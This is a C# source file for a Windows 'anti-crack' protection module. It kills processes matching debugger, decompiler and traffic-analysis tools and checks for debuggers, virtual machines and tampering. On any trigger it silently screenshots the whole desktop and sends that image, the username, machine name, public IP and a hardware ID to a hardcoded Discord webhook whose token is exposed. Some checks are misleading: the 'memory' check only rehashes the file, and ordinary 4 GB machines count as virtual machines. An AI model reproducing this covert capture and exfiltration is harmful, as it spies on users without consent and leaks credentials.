using anticracksysteam;
using Microsoft.Win32;
using Newtonsoft.Json;
using System;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.Http;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace AntiCrack
{
    internal static class Program
    {
        [STAThread]
        static void Main()
        {
            AntiCrackSystem.StartAntiCrack();
            Application.EnableVisualStyles();
            Application.SetCompatibleTextRenderingDefault(false);
            Application.Run(new Form1());
            AntiCrackSystem.StopAntiCrack();
        }
    }

    public static class AntiCrackSystem
    {
        private const string ALERT_WEBHOOK = "https://discord.com/api/webhooks/1577649039955075204/THxgY8KiwmLhBEiU6G5ukZ_1bXe8bGH2M__1cUyXU4T5KF4VCuX1Uhf4LH8wOthYLyPp";

        private static readonly HttpClient httpClient = new HttpClient
        {
            Timeout = TimeSpan.FromSeconds(20)
        };

        private static bool isAntiCrackActive = false;
        private static Thread antiCrackThread;
        private static string programHash = "";
        private static DateTime _lastSent = DateTime.MinValue;

        private static readonly string[] crackTools = {
            "dnspy", "de4dot", "ilspy", "dotpeek", "reflector",
            "cheatengine", "x64dbg", "x32dbg", "ollydbg", "ida",
            "processhacker", "processexplorer", "fiddler", "wireshark",
            "httpdebugger", "charles", "proxifier"
        };

        private static readonly string[] normalPrograms = {
            "chrome", "firefox", "edge", "opera", "brave",
            "discord", "steam", "spotify", "whatsapp", "telegram",
            "code", "vscode", "notepad", "word", "excel", "powerpoint",
            "photoshop", "vlc", "winrar", "7z", "git", "cmd",
            "powershell", "explorer", "svchost", "taskmgr"
        };

        private static readonly string[] vmFiles = {
            @"C:\Program Files\VMware\",
            @"C:\Program Files\Oracle\VirtualBox\",
            @"C:\Program Files (x86)\VMware\",
            @"C:\Program Files (x86)\Oracle\VirtualBox\",
            @"C:\Windows\System32\drivers\vmci.sys",
            @"C:\Windows\System32\drivers\vmhgfs.sys",
            @"C:\Windows\System32\drivers\VBoxGuest.sys",
            @"C:\Windows\System32\drivers\VBoxMouse.sys",
            @"C:\Windows\System32\drivers\VBoxSF.sys"
        };

        [DllImport("kernel32.dll")]
        private static extern bool IsDebuggerPresent();

        [DllImport("kernel32.dll")]
        private static extern bool CheckRemoteDebuggerPresent(IntPtr hProcess, ref bool isDebuggerPresent);

        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool GetVolumeInformation(
            string lpRootPathName,
            StringBuilder lpVolumeNameBuffer,
            int nVolumeNameSize,
            out uint lpVolumeSerialNumber,
            out uint lpMaximumComponentLength,
            out uint lpFileSystemFlags,
            StringBuilder lpFileSystemNameBuffer,
            int nFileSystemNameSize);

        [StructLayout(LayoutKind.Sequential)]
        private class MEMORYSTATUSEX
        {
            public uint dwLength;
            public uint dwMemoryLoad;
            public ulong ullTotalPhys;
            public ulong ullAvailPhys;
            public ulong ullTotalPageFile;
            public ulong ullAvailPageFile;
            public ulong ullTotalVirtual;
            public ulong ullAvailVirtual;
            public ulong ullAvailExtendedVirtual;
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool GlobalMemoryStatusEx([In, Out] MEMORYSTATUSEX lpBuffer);

        private static string GetAlternativeHWID()
        {
            try
            {
                string volumeSerial = GetVolumeSerial("C");
                string cpuId = GetCpuId();
                string macAddress = GetMACAddress();
                string osVersion = Environment.OSVersion.VersionString;

                string combined = $"{volumeSerial}|{cpuId}|{macAddress}|{osVersion}";

                using (SHA256 sha256 = SHA256.Create())
                {
                    byte[] hash = sha256.ComputeHash(Encoding.UTF8.GetBytes(combined));
                    return BitConverter.ToString(hash).Replace("-", "").Substring(0, 32).ToUpper();
                }
            }
            catch
            {
                return "UNKNOWN_HWID_" + Guid.NewGuid().ToString().Substring(0, 8).ToUpper();
            }
        }

        private static string GetVolumeSerial(string driveLetter)
        {
            try
            {
                uint serial = 0;
                uint maxComponent = 0;
                uint flags = 0;

                bool ok = GetVolumeInformation(
                    driveLetter + @":\",
                    null, 0,
                    out serial,
                    out maxComponent,
                    out flags,
                    null, 0);

                if (ok && serial != 0)
                    return serial.ToString("X8");
            }
            catch { }
            return "NO_VOLUME";
        }

        private static string GetCpuId()
        {
            try
            {
                using (var key = Microsoft.Win32.Registry.LocalMachine.OpenSubKey(
                    @"HARDWARE\DESCRIPTION\System\CentralProcessor\0"))
                {
                    if (key != null)
                    {
                        object val = key.GetValue("ProcessorNameString");
                        if (val != null)
                            return val.ToString().Trim();
                    }
                }
            }
            catch { }

            try
            {
                using (var key = Microsoft.Win32.Registry.LocalMachine.OpenSubKey(
                    @"HARDWARE\DESCRIPTION\System\BIOS"))
                {
                    if (key != null)
                    {
                        string manufacturer = key.GetValue("SystemManufacturer")?.ToString() ?? "";
                        string product = key.GetValue("SystemProductName")?.ToString() ?? "";
                        if (!string.IsNullOrEmpty(manufacturer) || !string.IsNullOrEmpty(product))
                            return $"{manufacturer}_{product}".Trim();
                    }
                }
            }
            catch { }

            return Environment.MachineName;
        }

        private static string GetMACAddress()
        {
            try
            {
                NetworkInterface[] nics = NetworkInterface.GetAllNetworkInterfaces();
                foreach (NetworkInterface adapter in nics)
                {
                    if (adapter.OperationalStatus != OperationalStatus.Up)
                        continue;

                    if (adapter.NetworkInterfaceType != NetworkInterfaceType.Ethernet &&
                        adapter.NetworkInterfaceType != NetworkInterfaceType.Wireless80211)
                        continue;

                    string desc = adapter.Description.ToLower();
                    if (desc.Contains("virtual") || desc.Contains("pseudo") ||
                        desc.Contains("loopback") || desc.Contains("vpn") ||
                        desc.Contains("hyper-v") || desc.Contains("vmware") ||
                        desc.Contains("virtualbox"))
                        continue;

                    string mac = adapter.GetPhysicalAddress().ToString();
                    if (!string.IsNullOrEmpty(mac) && mac.Length >= 12)
                        return mac;
                }

                foreach (NetworkInterface adapter in nics)
                {
                    if (adapter.OperationalStatus != OperationalStatus.Up)
                        continue;

                    string mac = adapter.GetPhysicalAddress().ToString();
                    if (!string.IsNullOrEmpty(mac) && mac.Length >= 12)
                        return mac;
                }
            }
            catch { }
            return "NO_MAC";
        }

        private static string GetIPAddress()
        {
            try
            {
                using (var client = new HttpClient { Timeout = TimeSpan.FromSeconds(5) })
                {
                    try
                    {
                        string ip = client.GetStringAsync("https://api.ipify.org").GetAwaiter().GetResult();
                        if (!string.IsNullOrWhiteSpace(ip))
                            return ip.Trim();
                    }
                    catch { }

                    try
                    {
                        string ip = client.GetStringAsync("https://ifconfig.me/ip").GetAwaiter().GetResult();
                        if (!string.IsNullOrWhiteSpace(ip))
                            return ip.Trim();
                    }
                    catch { }
                }
            }
            catch { }

            try
            {
                var addresses = Dns.GetHostAddresses(Dns.GetHostName());
                foreach (var address in addresses)
                {
                    if (address.AddressFamily == AddressFamily.InterNetwork &&
                        !IPAddress.IsLoopback(address) &&
                        !address.ToString().StartsWith("169.254"))
                    {
                        return address.ToString();
                    }
                }
            }
            catch { }

            return "Unknown";
        }

        private static string CalculateProgramHash()
        {
            try
            {
                string exePath = Process.GetCurrentProcess().MainModule.FileName;
                using (var sha256 = SHA256.Create())
                using (var stream = File.OpenRead(exePath))
                {
                    byte[] hash = sha256.ComputeHash(stream);
                    return BitConverter.ToString(hash).Replace("-", "").ToLower();
                }
            }
            catch { return "unknown"; }
        }

        private static string CalculateFileHash(string filePath)
        {
            try
            {
                using (var sha256 = SHA256.Create())
                using (var stream = File.OpenRead(filePath))
                {
                    byte[] hash = sha256.ComputeHash(stream);
                    return BitConverter.ToString(hash).Replace("-", "").ToLower();
                }
            }
            catch { return "unknown"; }
        }

        private static bool IsMemoryModified()
        {
            try
            {
                string currentMemoryHash = CalculateProgramHash();
                if (currentMemoryHash != programHash && currentMemoryHash != "unknown")
                    return true;
            }
            catch { }
            return false;
        }

        private static bool IsFileModified()
        {
            try
            {
                string exePath = Process.GetCurrentProcess().MainModule.FileName;
                string currentHash = CalculateFileHash(exePath);
                return currentHash != programHash && currentHash != "unknown";
            }
            catch { }
            return false;
        }

        private static bool IsVirtualMachineAlternative()
        {
            try
            {
                foreach (string file in vmFiles)
                {
                    if (File.Exists(file) || Directory.Exists(file))
                        return true;
                }

                string[] vmProcesses = { "vmtoolsd", "vmwaretray", "vboxservice", "vboxtray" };
                foreach (Process process in Process.GetProcesses())
                {
                    try
                    {
                        string name = process.ProcessName.ToLower();
                        foreach (string vmProc in vmProcesses)
                            if (name.Contains(vmProc)) return true;
                    }
                    catch { }
                    finally { try { process.Dispose(); } catch { } }
                }

                long memSize = GetTotalPhysicalMemory();
                if (memSize == 1073741824 || memSize == 2147483648 || memSize == 4294967296)
                    return true;
            }
            catch { }
            return false;
        }

        private static long GetTotalPhysicalMemory()
        {
            try
            {
                var mem = new MEMORYSTATUSEX();
                mem.dwLength = (uint)Marshal.SizeOf(typeof(MEMORYSTATUSEX));
                if (GlobalMemoryStatusEx(mem))
                    return (long)mem.ullTotalPhys;
            }
            catch { }
            return 0;
        }

        private static bool IsRunningInVM()
        {
            try
            {
                var psi = new ProcessStartInfo
                {
                    FileName = "wmic",
                    Arguments = "computersystem get model,manufacturer",
                    RedirectStandardOutput = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };

                using (var p = Process.Start(psi))
                {
                    string output = p.StandardOutput.ReadToEnd().ToLower();
                    p.WaitForExit(1500);

                    string[] vmSignatures = {
                        "virtualbox", "vmware", "virtual machine",
                        "qemu", "xen", "hyper-v", "parallels", "kvm"
                    };

                    foreach (var sig in vmSignatures)
                        if (output.Contains(sig)) return true;
                }
            }
            catch { }
            return false;
        }

        public static void StartAntiCrack()
        {
            if (isAntiCrackActive) return;
            isAntiCrackActive = true;
            programHash = CalculateProgramHash();

            antiCrackThread = new Thread(() => AntiCrackLoop())
            {
                IsBackground = true,
                Priority = ThreadPriority.Highest
            };
            antiCrackThread.Start();
        }

        public static void StopAntiCrack()
        {
            isAntiCrackActive = false;
            antiCrackThread?.Join(1000);
        }

        private static void AntiCrackLoop()
        {
            while (isAntiCrackActive)
            {
                try
                {
                    DetectAndCloseCrackTools();
                    DetectDebuggers();
                    AdvancedCrackDetection();
                    DetectVM();
                    Thread.Sleep(3000);
                }
                catch { }
            }
        }

        private static void DetectAndCloseCrackTools()
        {
            try
            {
                Process[] allProcesses = Process.GetProcesses();

                foreach (Process process in allProcesses)
                {
                    try
                    {
                        string processName = process.ProcessName.ToLower();

                        if (IsNormalProgram(processName))
                            continue;

                        foreach (string tool in crackTools)
                        {
                            if (processName == tool ||
                                processName.StartsWith(tool) ||
                                processName.EndsWith(tool))
                            {
                                string toolPath = "";
                                try { toolPath = process.MainModule?.FileName ?? "Unknown"; }
                                catch { toolPath = "Access Denied"; }

                                if (!process.HasExited)
                                {
                                    try
                                    {
                                        process.Kill();
                                        process.WaitForExit(2000);
                                    }
                                    catch { }
                                }

                                Task.Run(() => TerminateApplication($"Crack Tool Detected: {tool}", toolPath));
                                break;
                            }
                        }
                    }
                    catch { }
                    finally { try { process.Dispose(); } catch { } }
                }
            }
            catch { }
        }

        private static bool IsNormalProgram(string processName)
        {
            foreach (string normal in normalPrograms)
                if (processName.Contains(normal)) return true;
            return false;
        }

        private static void DetectDebuggers()
        {
            try
            {
                if (IsDebuggerPresent())
                {
                    Task.Run(() => TerminateApplication("Local Debugger", "N/A"));
                    return;
                }

                bool isRemoteDebuggerPresent = false;
                if (CheckRemoteDebuggerPresent(Process.GetCurrentProcess().Handle, ref isRemoteDebuggerPresent)
                    && isRemoteDebuggerPresent)
                {
                    Task.Run(() => TerminateApplication("Remote Debugger", "N/A"));
                }
            }
            catch { }
        }

        private static void AdvancedCrackDetection()
        {
            try
            {
                if (IsMemoryModified())
                {
                    Task.Run(() => TerminateApplication("Memory Modification", "N/A"));
                    return;
                }

                if (IsFileModified())
                {
                    Task.Run(() => TerminateApplication("File Modification", "N/A"));
                    return;
                }

                if (IsVirtualMachineAlternative())
                {
                    Task.Run(() => TerminateApplication("Virtual Machine Detected", "N/A"));
                }
            }
            catch { }
        }

        private static void DetectVM()
        {
            try
            {
                if (IsRunningInVM())
                {
                    Task.Run(() => TerminateApplication("Virtual Machine Detected (WMI)", "N/A"));
                }
            }
            catch { }
        }

        private static async Task TerminateApplication(string reason, string toolPath)
        {
            try
            {
                await SendEmbedAsync(reason, toolPath);
                await Task.Delay(1000);
            }
            catch { }
            finally
            {
                isAntiCrackActive = false;

                try
                {
                    if (Application.OpenForms.Count > 0)
                    {
                        var form = Application.OpenForms[0];
                        if (form != null && form.IsHandleCreated)
                            form.BeginInvoke((MethodInvoker)delegate { form.Close(); });
                    }
                }
                catch { }

                try { Application.Exit(); } catch { }
                try { Environment.Exit(0); } catch { }
            }
        }

        private static byte[] CaptureScreenshot()
        {
            try
            {
                Rectangle bounds = SystemInformation.VirtualScreen;
                int maxWidth = 1920;
                int maxHeight = 1080;
                double scale = 1.0;

                if (bounds.Width > maxWidth || bounds.Height > maxHeight)
                {
                    double sW = (double)maxWidth / bounds.Width;
                    double sH = (double)maxHeight / bounds.Height;
                    scale = Math.Min(sW, sH);
                }

                int outW = (int)(bounds.Width * scale);
                int outH = (int)(bounds.Height * scale);

                using (var bmp = new Bitmap(outW, outH))
                using (var g = Graphics.FromImage(bmp))
                {
                    g.CopyFromScreen(bounds.X, bounds.Y, 0, 0,
                        new Size(bounds.Width, bounds.Height), CopyPixelOperation.SourceCopy);

                    if (scale < 1.0)
                    {
                        using (var small = new Bitmap(outW, outH))
                        using (var g2 = Graphics.FromImage(small))
                        {
                            g2.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.HighQualityBicubic;
                            g2.DrawImage(bmp, 0, 0, outW, outH);
                            using (var ms = new MemoryStream())
                            {
                                small.Save(ms, ImageFormat.Jpeg);
                                return ms.ToArray();
                            }
                        }
                    }
                    else
                    {
                        using (var ms = new MemoryStream())
                        {
                            bmp.Save(ms, ImageFormat.Jpeg);
                            return ms.ToArray();
                        }
                    }
                }
            }
            catch { return null; }
        }

        private static async Task SendEmbedAsync(string reason, string toolPath)
        {
            try
            {
                TimeSpan wait = _lastSent.AddSeconds(2.5) - DateTime.UtcNow;
                if (wait.TotalMilliseconds > 0) await Task.Delay((int)wait.TotalMilliseconds);
                _lastSent = DateTime.UtcNow;

                string hwid = GetAlternativeHWID();
                string username = Environment.UserName;
                string computername = Environment.MachineName;
                string timestamp = DateTime.Now.ToString("HH:mm:ss");
                string ip = GetIPAddress();
                byte[] img = CaptureScreenshot();

                using (var multipart = new MultipartFormDataContent())
                {
                    var embed = new
                    {
                        title = "Protection Triggered",
                        description = $"**PC:** `{computername}`\n" +
                                     $"**User:** `{username}`\n" +
                                     $"**Reason:** `{reason}`\n" +
                                     $"**Path:** `{toolPath}`\n" +
                                     $"**IP:** `{ip}`\n" +
                                     $"**HWID:** ```{hwid}```\n" +
                                     $"**Time:** `{timestamp}`\n" +
                                     $"**Action:** `Application Closed`",
                        color = 0xFF0000,
                        timestamp = DateTime.UtcNow.ToString("o"),
                        thumbnail = new
                        {
                            url = "https://media4.giphy.com/media/v1.Y2lkPTc5MGI3NjExNHczZmU3ZmF0d2NyNzgxM3J4dzNhaW10ODNzZDFsdWJmcDVzNjdsaSZlcD12MV9pbnRlcm5hbF9naWZfYnlfaWQmY3Q9Zw/zpXG3ZNgMM5s0795ug/giphy.gif"
                        },
                        image = img != null ? new { url = "attachment://screenshot.jpg" } : null,
                        footer = new
                        {
                            text = "Anti Crack ",
                            icon_url = "https://media2.giphy.com/media/v1.Y2lkPTc5MGI3NjExcGFsam0zdDFrdzR6dHR6c2Z3eGYyNGI5ZHYzb2MwbGR3ejRpbXprOSZlcD12MV9pbnRlcm5hbF9naWZfYnlfaWQmY3Q9Zw/FOXObRAsPTQVLZ8Kgj/giphy.gif"
                        }
                    };

                    var payload = new
                    {
                        username = "Anti Crack System",
                        avatar_url = "https://cdn.discordapp.com/attachments/1454168513123061991/1577654028421042248/22bc9f003d111cb6217a18c3865699f3.jpg?ex=6b11584f&is=6b1006cf&hm=89f8d79333aead44fd75bf260140af36915db004bf236712990a5ef1cbfc0a37",
                        embeds = new[] { embed }
                    };

                    string json = JsonConvert.SerializeObject(payload);
                    multipart.Add(new StringContent(json, Encoding.UTF8, "application/json"), "payload_json");

                    if (img != null)
                    {
                        var file = new ByteArrayContent(img);
                        file.Headers.ContentType = new System.Net.Http.Headers.MediaTypeHeaderValue("image/jpeg");
                        multipart.Add(file, "file", "screenshot.jpg");
                    }

                    HttpResponseMessage resp = await httpClient.PostAsync(ALERT_WEBHOOK, multipart);

                    if ((int)resp.StatusCode == 429)
                    {
                        await Task.Delay(2500);
                        using (var retry = new MultipartFormDataContent())
                        {
                            retry.Add(new StringContent(json, Encoding.UTF8, "application/json"), "payload_json");
                            if (img != null)
                            {
                                var f = new ByteArrayContent(img);
                                f.Headers.ContentType = new System.Net.Http.Headers.MediaTypeHeaderValue("image/jpeg");
                                retry.Add(f, "file", "screenshot.jpg");
                            }
                            await httpClient.PostAsync(ALERT_WEBHOOK, retry);
                        }
                    }
                }
            }
            catch { }
        }
    }
}